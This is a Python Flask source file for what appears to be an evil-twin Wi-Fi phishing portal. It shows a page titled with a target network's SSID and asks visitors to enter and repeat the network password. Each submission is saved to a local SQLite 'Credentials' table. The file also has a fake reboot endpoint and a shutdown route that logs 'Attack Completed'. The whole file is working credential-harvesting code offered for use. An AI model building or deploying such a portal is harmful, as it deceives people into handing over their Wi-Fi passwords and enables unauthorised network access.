from flask import (
    Flask, render_template, request, abort
)
import sqlite3
import os
from dotenv import load_dotenv
import signal
import time
from werkzeug.exceptions import HTTPException


load_dotenv()

SSID = os.getenv('SSID')

create_table_query = """
CREATE TABLE IF NOT EXISTS Credentials (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT NOT NULL,
    password TEXT NOT NULL
);
"""

insert_query = "INSERT INTO Credentials (username, password) VALUES (?, ?)"

with sqlite3.connect('credentials.db') as connection:
    cursor = connection.cursor()
    cursor.execute(create_table_query)
    connection.commit()

def print_info(msg):
    print(f"[INFO] \033[91m{msg}\033[0m")


app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == 'POST':
        password1 = request.form['password']
        password2 = request.form['repeat_password']
        if password1 == password2:
            with sqlite3.connect('credentials.db') as connection:
                cursor = connection.cursor()
                cursor.execute(insert_query, (password1, password2))
                connection.commit()
            print_info("Received Password")
            return render_template('index.html', ssid=SSID, valid_form=True)
        else:
            return render_template('index.html', ssid=SSID, valid_form=False,
                                   error='Passwords must match')
    return render_template('index.html', ssid=SSID)

@app.route('/reboot', methods=['POST'])
def fake_reboot():
    abort(503)

@app.route('/shutdown_endpoint', methods=['POST'])
def handle_shutdown():
    print_info("Attack Completed: Shutting Down...")
    time.sleep(3)
    os.kill(os.getpid(), signal.SIGINT)
    return "Server is shutting down...", 200

@app.errorhandler(HTTPException)
def handle_http_exception(e):
    return render_template('http_exception.html', error=e), e.code


if __name__ == '__main__':
    app.run()